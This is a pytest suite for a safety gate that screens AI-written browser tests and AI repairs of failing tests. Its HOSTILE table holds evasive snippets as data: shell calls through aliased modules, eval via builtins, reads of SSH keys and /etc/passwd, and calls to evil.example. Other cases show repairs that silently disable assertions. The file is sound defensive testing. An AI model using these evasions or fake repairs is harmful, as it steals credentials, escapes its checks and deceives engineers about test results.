"""The safety gate for AI-written tests: hostile code is caught however it is spelled, ordinary test code is left alone."""
from __future__ import annotations

import pytest

from stlc.services.automation.static_checks import diff_guard, run_static_checks

HEAD = "import pytest\nfrom playwright.sync_api import Page, expect\n"
TEST = '@pytest.mark.testcase("TC-001")\ndef test_a(page: Page, tmp_path_not_used=None):\n'
CHECK = '    expect(page.get_by_role("heading", name="Home")).to_be_visible()\n'


def check(code: str, hosts=("localhost",)):
    return run_static_checks({"tests/test_x.py": code}, set(hosts), check_installed=False)


def body(lines: str, imports: str = "", params: str = "page: Page") -> str:
    return f'{HEAD}{imports}\n\n@pytest.mark.testcase("TC-001")\ndef test_a({params}):\n' + "".join(f"    {x}\n" for x in lines.split("\n")) + CHECK


HOSTILE = {
    "from-import": ("CODE_FORBIDDEN_CALL", 'system("id")', "from os import system"),
    "module alias": ("CODE_FORBIDDEN_CALL", 'o.system("id")', "import os as o"),
    "module stored in a variable": ("CODE_FORBIDDEN_CALL", 'x = os\nx.system("id")', "import os"),
    "builtin stored in a variable": ("CODE_FORBIDDEN_CALL", 'run = eval\nrun("1")', ""),
    "builtins by subscript": ("CODE_FORBIDDEN_CALL", '__builtins__["ev" + "al"]("1")', ""),
    "class internals": ("CODE_FORBIDDEN_CALL", "().__class__.__base__.__subclasses__()", ""),
    "internals in a format string": ("CODE_FORBIDDEN_CALL", '("{0.__cl" + "ass__}").format(page)', ""),
    "module inside a module": ("CODE_FORBIDDEN_CALL", 'random._os.system("id")', "import random"),
    "public module inside a module": ("CODE_FORBIDDEN_CALL", 'uuid.os.system("id")', "import uuid"),
    "own browser": ("CODE_FORBIDDEN_CALL", "sync_playwright().start()", "from playwright.sync_api import sync_playwright"),
    "other program as browser": ("CODE_FORBIDDEN_CALL", 'page.context.browser.browser_type.launch(executable_path="/bin/sh")', ""),
    "plain urllib": ("CODE_FORBIDDEN_CALL", "urllib.request.urlopen(page.url)", "import urllib.request"),
    "code in an annotation": ("CODE_FORBIDDEN_CALL", "def f(x: eval('1')): pass", ""),
    "star import": ("CODE_IMPORT", "pass", "from os import *"),
    "relative import": ("CODE_IMPORT", "pass", "from . import conftest"),
    "read a file": ("CODE_FILE_ACCESS", '(Path.home() / ".ssh" / "id_rsa").read_text()', "from pathlib import Path"),
    "delete a file": ("CODE_FILE_ACCESS", 'Path("/tmp/x").unlink()', "from pathlib import Path"),
    "open a path held in a variable": ("CODE_FILE_ACCESS", 'p = Path("/etc") / "passwd"\np.open()', "from pathlib import Path"),
    "write outside the run": ("CODE_FILE_ACCESS", 'page.screenshot(path="../../x.png")', ""),
    "change the environment": ("CODE_ENV_WRITE", 'os.environ["STLC_ALLOWED_HOSTS"] = "x"', "import os"),
    "assembled URL": ("CODE_HOST", 'page.goto("http" + "://evil.example")', ""),
    "f-string URL": ("CODE_HOST", 'page.goto(f"https://evil.example/{page.url}")', ""),
    "skip by from-import": ("CODE_SKIP", 'skip("later")', "from pytest import skip"),
    "skip by marker variable": ("CODE_SKIP", "pytest.mark.skip", ""),
    "skip at run time": ("CODE_SKIP", "request.node.add_marker('x')", ""),
}


@pytest.mark.parametrize("name", HOSTILE)
def test_hostile_code_is_blocked_however_it_is_spelled(name):
    code, lines, imports = HOSTILE[name]
    assert code in {f.code for f in check(body(lines, imports)).blockers}


@pytest.mark.parametrize("fixture", ["monkeypatch", "pytester"])
def test_fixtures_that_can_switch_off_the_guards_are_blocked(fixture):
    assert "CODE_FORBIDDEN_FIXTURE" in {f.code for f in check(body("pass", params=f"page, {fixture}")).blockers}


def test_app_owned_fixtures_may_not_be_redefined():
    code = body("pass") + "\n@pytest.fixture(autouse=True)\ndef _restrict_browser_network():\n    yield\n"
    assert "CODE_APP_OWNED" in {f.code for f in check(code).blockers}


# Real-looking tests an engineer would approve. A false alarm here costs the user the single automatic correction.
LEGITIMATE = '''
import json
import os
import random
import re
import string
import uuid
from collections.abc import Callable
from dataclasses import dataclass
from datetime import datetime, timedelta, timezone
from pathlib import Path
from urllib.parse import urljoin

import httpx
import pytest
from playwright.sync_api import Page, expect

NAME = "Project " + uuid.uuid4().hex[:8]
ROW = re.compile(r"^total: \\d+$")


@dataclass
class Menu:
    page: Page

    def open(self) -> None:
        self.page.get_by_role("button", name="Actions").click()


@pytest.fixture
def project(api_client, cleanup):
    created = api_client.post("/projects", json={"title": NAME}).json()
    cleanup.add(f"/projects/{created['id']}")
    return created


@pytest.mark.testcase("TC-001")
def test_menu(logged_in_page: Page, project: dict):
    menu = Menu(logged_in_page)
    menu.open()
    input = logged_in_page.get_by_label("Search")
    input.fill(project["title"])
    expect(logged_in_page.get_by_role("listitem")).to_have_count(1)
    expect(logged_in_page.get_by_text(ROW)).not_to_be_visible()


@pytest.mark.testcase("TC-002")
@pytest.mark.parametrize("title", ["a", "b" * 250])
def test_api(api_client: httpx.Client, title, env: Callable[[str], str]):
    due = (datetime.now(timezone.utc) + timedelta(days=1)).isoformat()
    r = api_client.post("/projects", json={"title": title, "due": due, "user": os.environ.get("STLC_TEST_USERNAME")})
    assert r.status_code == httpx.codes.CREATED, r.text
    data = json.loads(r.text)
    assert isinstance(data["id"], int) and data["title"] == title
    found = False
    for p in api_client.get("/projects").json()["items"]:
        if p["id"] == data["id"]:
            found = True
    assert found


@pytest.mark.testcase("TC-003")
def test_upload_and_download(logged_in_page, tmp_path, web_base_url):
    f = tmp_path / ("".join(random.choices(string.ascii_lowercase, k=6)) + ".txt")
    f.write_text("hello")
    logged_in_page.goto(urljoin(web_base_url, "/files"))
    logged_in_page.get_by_label("File").set_input_files(f)
    with logged_in_page.expect_download() as info:
        logged_in_page.get_by_role("link", name="Download").click()
    assert Path(info.value.path()).read_text() == "hello"


@pytest.mark.testcase("TC-004")
def test_rejected(api_client):
    errors = []
    try:
        api_client.get("/admin").raise_for_status()
    except httpx.HTTPStatusError as e:
        errors.append(e.response.status_code)
    assert errors == [403]
'''


def test_ordinary_tests_raise_no_finding():
    assert [f.message for f in check(LEGITIMATE).findings] == []


# ---------------------------------------------------------------------------------------------- can the test fail at all?
def assertion_codes(lines: str) -> set[str]:
    code = HEAD + TEST + "".join(f"    {x}\n" for x in lines.split("\n"))
    return {f"{f.level.value} {f.code}" for f in check(code).findings}


@pytest.mark.parametrize("lines", [
    "assert True", "assert 1 == 1", "assert page.url == 'x' or True", "assert (page.url == 'x', 'message')", "assert len(page.context.pages) >= 0",
    "expected = 'x'\nassert expected == 'x'", "title = page.title\nassert title == title",
    "try:\n    assert page.url == 'x'\nexcept Exception:\n    pass", "try:\n    assert page.url == 'x'\nexcept:\n    print('failed')",
    "with pytest.raises(AssertionError):\n    expect(page).to_have_title('x')",
    "return\nassert page.url == 'x'", "if False:\n    assert page.url == 'x'"])
def test_a_test_that_can_never_fail_is_blocked(lines):
    assert "BLOCKER CODE_NO_ASSERTION" in assertion_codes(lines)


@pytest.mark.parametrize("lines", [
    "if page.get_by_text('x').count():\n    assert page.url == 'x'", "for row in page.get_by_role('row').all():\n    expect(row).to_be_visible()",
    "if page.url == 'y':\n    return\nassert page.url == 'x'"])
def test_a_test_that_may_check_nothing_is_a_warning(lines):
    assert assertion_codes(lines) == {"WARNING CODE_CONDITIONAL_ASSERTION"}


@pytest.mark.parametrize("lines", [
    "expect(page.get_by_text('x')).not_to_be_visible()",                                       # was reported as 'no assertion' before
    "ok = False\nif page.url:\n    ok = True\nassert ok", "seen = []\npage.on('dialog', lambda d: seen.append(d.message))\nassert seen == ['x']",
    "try:\n    page.click('x')\nfinally:\n    assert page.url == 'x'", "if page.url == 'y':\n    pytest.fail('wrong page')\nassert page.url == 'x'",
    "try:\n    assert page.url == 'x'\nexcept AssertionError:\n    page.screenshot(path='a.png')\n    raise",
    "with pytest.raises(ValueError):\n    int(page.url)"])
def test_real_assertions_are_accepted(lines):
    assert assertion_codes(lines) == set()


def test_checking_only_the_page_body_is_a_warning():
    assert assertion_codes("expect(page.locator('body')).to_be_visible()") == {"WARNING CODE_GENERIC_ASSERTION"}


# ---------------------------------------------------------------------------------------------- repairs
BEFORE = "r = page.url\nassert r == 'x'\nexpect(page.get_by_role('heading', name='Home')).to_be_visible()"


def repair(after: str, before: str = BEFORE) -> set[str]:
    wrap = lambda s: HEAD + TEST + "".join(f"    {x}\n" for x in s.split("\n"))  # noqa: E731 - local shorthand
    return {f.code for f in diff_guard({"t": wrap(before)}, {"t": wrap(after)}).blockers}


@pytest.mark.parametrize("after", [
    BEFORE.replace("get_by_role('heading', name='Home')", "get_by_text('Home', exact=True)"),              # healed locator
    "page.goto('/')\npage.wait_for_url('**/home')\n" + BEFORE, BEFORE.replace("to_be_visible()", "to_be_visible(timeout=20000)"),
    BEFORE.replace("r = page.url", "r = page.evaluate('location.href')")])
def test_honest_repairs_pass(after):
    assert repair(after) == set()


@pytest.mark.parametrize("after,code", [
    (BEFORE.replace("assert r == 'x'", "try:\n    assert r == 'x'\nexcept AssertionError:\n    pass"), "REPAIR_ASSERTION_DISABLED"),
    ("return\n" + BEFORE, "REPAIR_ASSERTION_DISABLED"),
    (BEFORE.replace("assert r == 'x'", "if r == 'x':\n    assert r == 'x'"), "REPAIR_ASSERTION_DISABLED"),
    ("if page.url != 'x':\n    return\n" + BEFORE, "REPAIR_ASSERTION_DISABLED"),
    (BEFORE.replace("r = page.url", "r = 'x'"), "REPAIR_ASSERTION_DISABLED"),
    (BEFORE.replace("get_by_role('heading', name='Home')", "locator('body')"), "REPAIR_ASSERTION_GENERIC"),
    (BEFORE.replace("get_by_role('heading', name='Home')", "get_by_role('heading').or_(page.locator('body'))"), "REPAIR_ASSERTION_GENERIC"),
    (BEFORE.replace("assert r == 'x'", "assert not r == 'x'"), "REPAIR_ASSERTION_CHANGED")])
def test_repairs_that_hide_the_failure_are_refused(after, code):
    assert code in repair(after)


def test_a_repair_may_not_remove_a_negative_assertion():
    before = "expect(page.get_by_text('Error')).not_to_be_visible()\nexpect(page).to_have_title('Home')"
    assert "REPAIR_ASSERTIONS_REMOVED" in repair("expect(page).to_have_title('Home')", before)
    assert "REPAIR_ASSERTION_CHANGED" in repair(before.replace("not_to_be_visible", "to_be_visible"), before)
